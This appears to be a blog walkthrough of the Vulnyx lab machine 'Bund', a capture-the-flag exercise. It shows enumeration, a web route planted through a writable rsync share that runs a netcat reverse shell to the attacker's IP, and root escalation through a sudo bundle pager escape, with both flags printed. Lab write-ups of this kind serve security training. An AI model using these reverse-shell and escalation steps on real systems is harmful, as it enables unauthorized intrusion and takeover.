---
date: 2024-12-07T20:47:00+08:00
title : 'Vulnyx-Bund'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ mkdir nmapscan; nmap `cat ip.note` -sT -sVC -p 22,80,873,9393 -o nmapscan/nmaptcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp   open  http    Apache httpd 2.4.56 ((Debian))
|_http-server-header: Apache/2.4.56 (Debian)
|_http-title: Site doesn't have a title (text/html).
873/tcp  open  rsync   (protocol version 31)
9393/tcp open  http    WEBrick httpd 1.8.1 (Ruby 2.7.4 (2021-07-07))
|_http-title: Site doesn't have a title (text/html;charset=utf-8).
|_http-server-header: WEBrick/1.8.1 (Ruby/2.7.4/2021-07-07)
MAC Address: 08:00:27:33:67:DD (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ git clone https://github.com/DingSir404/rsync-enum.git
```

我写了一个简单的工具用来进行枚举

```text
$ python rsync_crack.py -t 192.168.31.215 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
1480/220560 [00:10<26:15, 139.04个/s]  [+] 发现: fileadmin

$ rsync 192.168.31.215::fileadmin

drwxrwxrwx          4,096 2023/05/27 10:40:29 .
-rwxrwxrwx             14 2023/05/27 06:00:12 Gemfile
-rwxrwxrwx            370 2023/05/27 06:01:38 Gemfile.lock
-rwxrwxrwx             75 2023/05/27 10:30:25 app.rb
```

修改一下 app.rb 的内容

```text
$ cat app.rb
require 'sinatra'
require 'shotgun'

get '/' do
  "Under Construction"
end

get '/shell' do
  `nc -e /bin/sh 192.168.31.240 1234`
end

$ rsync app.rb 192.168.31.215::fileadmin/app.rb
$ curl http://192.168.31.215/shell
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.56 (Debian) Server at 192.168.31.215 Port 80</address>
</body></html>

$ curl http://192.168.31.215:9393/shell
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.240] from (UNKNOWN) [192.168.31.215] 60420
id
uid=1000(axel) gid=1000(axel) grupos=1000(axel)

axel@bund:~$ cat user.txt
2cbcb2f721f743c1a42dcd092dc571ea

axel@bund:~$ sudo -l
Matching Defaults entries for axel on bund:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User axel may run the following commands on bund:
    (root) NOPASSWD: /usr/local/bin/bundle

axel@bund:~$ sudo bundle --help
!sh

# id
uid=0(root) gid=0(root) grupos=0(root)

root@bund:~# cat root.txt
812efa110d7a6029cbf87d5b97d53691
```
